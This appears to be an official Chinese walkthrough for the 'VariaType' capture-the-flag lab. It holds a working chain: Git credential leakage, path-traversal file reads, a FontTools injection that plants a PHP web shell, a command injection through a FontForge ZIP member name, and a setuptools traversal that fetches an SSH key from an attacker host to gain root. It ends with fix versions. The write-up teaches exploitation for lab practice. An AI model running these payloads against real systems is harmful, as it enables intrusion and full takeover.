# VariaType — 官方题解

## 初始侦察与虚拟主机发现

先枚举目标服务：

~~~bash
$ nmap -sC -sV -p- <TARGET_IP>
22/tcp open  ssh
80/tcp open  http
~~~

HTTP 重定向和页面内容会提供虚拟主机线索。确认主站和 Portal 后，将两个主机名加入 hosts：

~~~text
<TARGET_IP> variatype.test portal.variatype.test
~~~

## Git 历史中的门户凭据

Portal 的 Git 元数据可匿名访问。克隆仓库并检查认证文件历史：

~~~bash
$ git clone http://portal.variatype.test/.git portal-source
$ git -C portal-source log --all -p -- auth.php
+    'gitbot' => 'MossyHarborSilverJuniperOrbitQuartz'
~~~

历史提交中保留了验证账户的旧凭据。当前版本已将密码哈希移出 Web 文档根目录，因此需要检查 Git 历史对象，而不能只读取当前文件。使用历史凭据登录 Portal，确认 Dashboard 和 Project deliveries 页面可访问。

## 文件读取与 FontTools Web 执行

下载处理程序对输入文件名只执行一次 `str_replace('../', '')`，再拼接交付目录。相邻点和斜杠可以绕过该过滤。读取 Nginx 配置和 Flask 源码：

~~~bash
$ curl -sS -b cookies.txt --get \
  --data-urlencode 'f=....//....//....//....//....//etc/nginx/sites-available/default' \
  http://portal.variatype.test/download.php

$ curl -sS -b cookies.txt --get \
  --data-urlencode 'f=....//....//....//....//....//opt/variatype/app.py' \
  http://portal.variatype.test/download.php
~~~

Flask 调用 FontTools 4.50.0 的 `varLib` CLI 处理 DesignSpace。CVE-2025-66034 允许不受约束的输出文件名越过临时目录；DesignSpace 的 `labelname` 内容又会进入生成字体数据。本 Lab 中 Flask 用户属于 `www-data` 组，Portal 文档根目录对该组可写。

将 variable-font 输出文件名指向 Portal 的 PHP 文档根目录，并在 labelname 中嵌入 PHP 代码。上传仍需提供有效 TTF/OTF master fonts：

~~~xml
<variable-font name="VariaType"
               filename="/var/www/portal.variatype.test/public/variatype-shell.php">
  <axis-subsets><axis-subset name="Weight"/></axis-subsets>
</variable-font>
<labelname xml:lang="en"><![CDATA[
VariaType output: <?php echo shell_exec($_REQUEST["cmd"]);?>]]]]><![CDATA[>]]></labelname>
~~~

通过主站正常生成表单提交文件。生成后确认 PHP 执行身份：

~~~bash
$ curl -sS -d 'cmd=id' http://portal.variatype.test/variatype-shell.php
VariaType output: uid=33(www-data) gid=33(www-data) groups=33(www-data)
~~~

## 从 www-data 到 Steve

Cron 每两分钟以 Steve 身份运行字体处理脚本：

~~~bash
$ cat /etc/cron.d/variatype
*/2 * * * * steve /home/steve/bin/process_client_submissions.sh >/dev/null 2>&1

$ cat /home/steve/bin/process_client_submissions.sh
~~~

脚本从 Portal 共享目录处理指定的客户提交归档。外层文件名白名单没有约束归档内部成员名称。FontForge 20230101 在归档处理过程中将成员名拼入 shell 命令并交给 `system()` 执行，对应 CVE-2024-25082。

使用 Python 创建 ZIP，让内部成员名称触发命令替换。下面的示例将 Steve 的 Flag 复制到 Portal 共享目录，以便通过正常下载功能取回：

~~~python
import base64
import zipfile

payload = (
    "import shutil;"
    "shutil.copyfile('/home/steve/user.txt',"
    "'/var/www/portal.variatype.test/public/files/user_proof.txt')"
)
encoded = base64.urlsafe_b64encode(payload.encode()).decode()
member = f"""$(python3 -c "import base64;exec(base64.urlsafe_b64decode('{encoded}'))").ttf"""

with zipfile.ZipFile("validation-job.zip", "w", compression=zipfile.ZIP_DEFLATED) as archive:
    archive.writestr(member, open("master-light.ttf", "rb").read())
~~~

将 `validation-job.zip` 写入 Portal 共享目录。先将归档编码，再通过 Web 执行入口写入共享目录：

~~~bash
$ base64 -w0 validation-job.zip > archive.b64
$ ARCHIVE=$(cat archive.b64)
$ curl -sS -b cookies.txt --data-urlencode "cmd=printf '%s' '$ARCHIVE' | base64 -d > /var/www/portal.variatype.test/public/files/validation-job.zip" http://portal.variatype.test/variatype-shell.php
~~~

等待 Cron 处理，再从 Portal 下载 `user_proof.txt`。该文件内容就是 Steve 阶段的 User Flag。

## 从 Steve 到 Root

检查 sudo 权限：

~~~bash
$ sudo -l
User steve may run the following commands on variatype:
    (root) NOPASSWD: /usr/bin/python3 /opt/font-tools/install_validator.py *
~~~

安装器使用系统 Python 的 setuptools `PackageIndex.download()` 下载验证插件。确认系统 Python 实际加载的版本：

~~~bash
$ /usr/bin/python3 -c 'import setuptools; print(setuptools.__version__, setuptools.__file__)'
78.1.0 /usr/local/lib/python3.11/dist-packages/setuptools/__init__.py
~~~

setuptools 78.1.0 的 PackageIndex 下载逻辑会解析 URL 文件名并执行 URL 解码；没有验证解码后的路径是否仍在插件目录内时，编码的路径分隔符可能变成绝对路径。由于 Steve 可以通过 sudo 以 Root 身份运行安装器，路径越界写入继承 Root 权限。这对应 CVE-2025-47273，修复版本为 78.1.1。

在攻击机生成 SSH 密钥，并准备一个对任意请求路径都返回公钥内容的 HTTP 服务。将以下内容保存为 `key_server.py`：

~~~python
from http.server import BaseHTTPRequestHandler, HTTPServer
from pathlib import Path

class Handler(BaseHTTPRequestHandler):
    def do_GET(self):
        body = Path("authorized_keys").read_bytes()
        self.send_response(200)
        self.send_header("Content-Length", str(len(body)))
        self.end_headers()
        self.wfile.write(body)

HTTPServer(("0.0.0.0", 8000), Handler).serve_forever()
~~~

~~~bash
$ ssh-keygen -t ed25519 -N '' -f id_ed25519
$ cp id_ed25519.pub authorized_keys
$ python3 key_server.py
~~~

将下面的 Python 操作放入下一份归档的内部成员命令替换中，并通过 PHP 执行入口再次上传 `validation-job.zip`。该操作以 Steve 身份调用 sudo 安装器：

~~~python
import subprocess

subprocess.run([
    "sudo", "/usr/bin/python3", "/opt/font-tools/install_validator.py",
    "http://<ATTACKER_IP>:8000/%2Froot%2F.ssh%2Fauthorized_keys"
], check=True)
~~~

使用对应私钥验证 Root 身份：

~~~bash
$ ssh -i id_ed25519 root@<TARGET_IP>
# id
uid=0(root) gid=0(root) groups=0(root)
~~~

## 修复建议与版本对照

| 组件 | 靶机版本 | 漏洞 | 修复版本/上游修复 |
|---|---|---|---|
| FontTools | 4.50.0 | CVE-2025-66034 | 4.60.2 |
| FontForge | 20230101，固定上游提交 | CVE-2024-25082 | 上游 PR #5367 |
| setuptools | 78.1.0 | CVE-2025-47273 | 78.1.1 |

Portal Git 元数据暴露与单次路径过滤属于重建业务中的配置/实现问题，不应误标为上述第三方组件 CVE。原始私有 Flask 源码不可得；普通 Flask/PHP 业务层为独立重建。
